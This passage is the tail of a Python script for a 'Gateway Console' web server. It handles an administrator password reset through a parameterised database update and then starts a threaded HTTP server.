        with STORE.connect() as db:
            cursor = db.execute("UPDATE users SET password_hash=? WHERE username=?", (hash_password(args.reset_password), args.reset_user))
            if cursor.rowcount != 1:
                parser.error(f"user not found: {args.reset_user}")
        print(f"Password reset for {args.reset_user}")
        return
    server = ThreadingHTTPServer((args.host, args.port), Handler)
    print(f"Gateway Console listening on http://{args.host}:{args.port}")
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        pass
    finally:
        server.server_close()


if __name__ == "__main__":
    main()

